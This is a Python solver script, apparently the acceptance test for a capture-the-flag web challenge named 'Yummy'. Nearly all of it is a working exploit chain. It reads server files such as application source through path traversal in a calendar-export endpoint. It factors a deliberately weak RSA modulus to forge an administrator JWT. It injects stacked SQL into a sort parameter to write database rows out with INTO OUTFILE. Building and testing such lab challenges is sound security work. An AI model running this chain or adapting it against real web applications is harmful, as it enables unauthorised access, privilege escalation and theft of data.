#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import time
import uuid
from pathlib import Path

import jwt
import requests
import sympy
from Crypto.PublicKey import RSA


BASE_URL = os.environ.get("BASE_URL", "http://127.0.0.1:18080").rstrip("/")


def require(condition: bool, message: str) -> None:
    if not condition:
        raise RuntimeError(message)


def auth_headers(token: str) -> dict[str, str]:
    return {"Cookie": f"X-AUTH-Token={token}"}


def read_through_calendar_export(
    session: requests.Session,
    customer_token: str,
    appointment_id: str,
    path: str,
) -> str:
    headers = auth_headers(customer_token)
    reminder = session.get(
        f"{BASE_URL}/reminder/{appointment_id}",
        headers=headers,
        allow_redirects=False,
        timeout=15,
    )
    require(
        reminder.status_code == 302
        and reminder.headers.get("Location", "").startswith("/export/"),
        f"calendar reminder failed: HTTP {reminder.status_code}",
    )

    traversal = "../" * 6 + path.lstrip("/")
    raw_url = f"{BASE_URL}/export/{traversal}"
    prepared = session.prepare_request(
        requests.Request("GET", raw_url, headers=headers)
    )
    prepared.url = raw_url
    response = session.send(prepared, allow_redirects=False, timeout=15)
    body = response.content.decode("utf-8", errors="replace")
    require(
        response.status_code == 200 and body,
        f"file read failed for {path}: HTTP {response.status_code}",
    )
    return body


def recover_administrator_token(customer_token: str) -> str:
    payload = jwt.decode(
        customer_token,
        options={"verify_signature": False},
        algorithms=["RS256"],
    )
    modulus = int(payload["jwk"]["n"])
    exponent = int(payload["jwk"].get("e", 65537))
    factors = sympy.factorint(modulus)
    primes = [
        int(prime)
        for prime, power in factors.items()
        if power == 1
    ]
    require(len(primes) == 2, f"unexpected RSA factors: {factors}")
    small_factor = next(
        (prime for prime in primes if 2**19 <= prime < 2**20),
        None,
    )
    require(small_factor is not None, "JWT modulus did not contain the expected weak factor")

    large_factor = modulus // small_factor
    private_exponent = pow(
        exponent,
        -1,
        (large_factor - 1) * (small_factor - 1),
    )
    private_key = RSA.construct(
        (modulus, exponent, private_exponent, large_factor, small_factor)
    )

    forged_payload = dict(payload)
    now = int(time.time())
    forged_payload["role"] = "administrator"
    forged_payload["iat"] = now
    forged_payload["exp"] = now + 3600
    return jwt.encode(
        forged_payload,
        private_key.export_key(),
        algorithm="RS256",
    )


def main() -> int:
    session = requests.Session()
    email = f"yummy-web-{uuid.uuid4().hex[:12]}@example.test"
    password = "YummyWebChallenge!2026"

    response = session.post(
        f"{BASE_URL}/register",
        json={"email": email, "password": password},
        timeout=15,
    )
    require(response.status_code == 201, f"registration failed: HTTP {response.status_code}")

    response = session.post(
        f"{BASE_URL}/login",
        json={"email": email, "password": password},
        timeout=15,
    )
    require(response.status_code == 200, f"login failed: HTTP {response.status_code}")
    customer_token = session.cookies.get("X-AUTH-Token")
    require(customer_token is not None, "login did not issue X-AUTH-Token")

    response = session.post(
        f"{BASE_URL}/book",
        data={
            "name": "Web Challenge Guest",
            "email": email,
            "phone": "555-0191",
            "date": "2026-12-28",
            "time": "19:00",
            "people": "2",
            "message": "Independent Web Challenge acceptance",
        },
        allow_redirects=False,
        timeout=15,
    )
    require(response.status_code == 302, f"booking failed: HTTP {response.status_code}")

    dashboard = session.get(
        f"{BASE_URL}/dashboard",
        headers=auth_headers(customer_token),
        timeout=15,
    )
    require(dashboard.status_code == 200, "customer dashboard did not load")
    match = re.search(r"/reminder/([0-9]+)", dashboard.text)
    require(match is not None, "new reservation was not visible in the customer dashboard")
    appointment_id = match.group(1)

    manifest_path = Path(__file__).resolve().parents[1] / "flags" / "releases" / "0.1.0.json"
    expected_flags = json.loads(manifest_path.read_text(encoding="utf-8"))["flags"]

    web_flag = read_through_calendar_export(
        session,
        customer_token,
        appointment_id,
        "/opt/app/flags/web.txt",
    ).strip()
    require(web_flag == expected_flags["web"], "calendar-export traversal returned the wrong Web Flag")

    app_source = read_through_calendar_export(
        session, customer_token, appointment_id, "/opt/app/app.py"
    )
    signature_source = read_through_calendar_export(
        session, customer_token, appointment_id, "/opt/app/config/signature.py"
    )
    require("CLIENT.MULTI_STATEMENTS" in app_source, "application source did not expose multi-statement behavior")
    require("ORDER BY appointment_date " in app_source, "application source did not expose the vulnerable sort query")
    require("randprime(2**19, 2**20)" in signature_source, "RSA weak-factor source was not readable")

    administrator_token = recover_administrator_token(customer_token)
    admin_headers = auth_headers(administrator_token)
    admin = session.get(
        f"{BASE_URL}/admindashboard",
        headers=admin_headers,
        timeout=15,
    )
    require(admin.status_code == 200, f"forged administrator token rejected: HTTP {admin.status_code}")
    require("Reservation management" in admin.text, "staff reservation page did not render")
    for name in ("Amelia Chen", "Noah Patel", "Grace Lin", "Oliver Brooks"):
        require(name in admin.text, f"seeded reservation {name!r} is missing from the staff dashboard")

    output_path = f"/data/web-exports/yummy-database-flag-{uuid.uuid4().hex}.txt"
    order_parameter = (
        "DESC; "
        "SELECT note FROM staff_notes WHERE note_id = 9003 "
        f"INTO OUTFILE '{output_path}';"
        "#"
    )
    injection_response = session.get(
        f"{BASE_URL}/admindashboard",
        params={"s": "", "o": order_parameter},
        headers=admin_headers,
        timeout=20,
    )
    require(
        injection_response.status_code in (200, 500),
        f"unexpected SQL injection response: HTTP {injection_response.status_code}",
    )

    database_flag = read_through_calendar_export(
        session,
        customer_token,
        appointment_id,
        output_path,
    ).strip()
    require(
        database_flag == expected_flags["database"],
        f"SQL injection did not return the database Flag: {database_flag!r}",
    )

    print(
        "Yummy Web Challenge passed: calendar-export file disclosure -> "
        "JWT administrator access -> reservation SQL injection -> database Flag."
    )
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        raise SystemExit(f"Yummy Web Challenge acceptance failed: {exc}") from exc
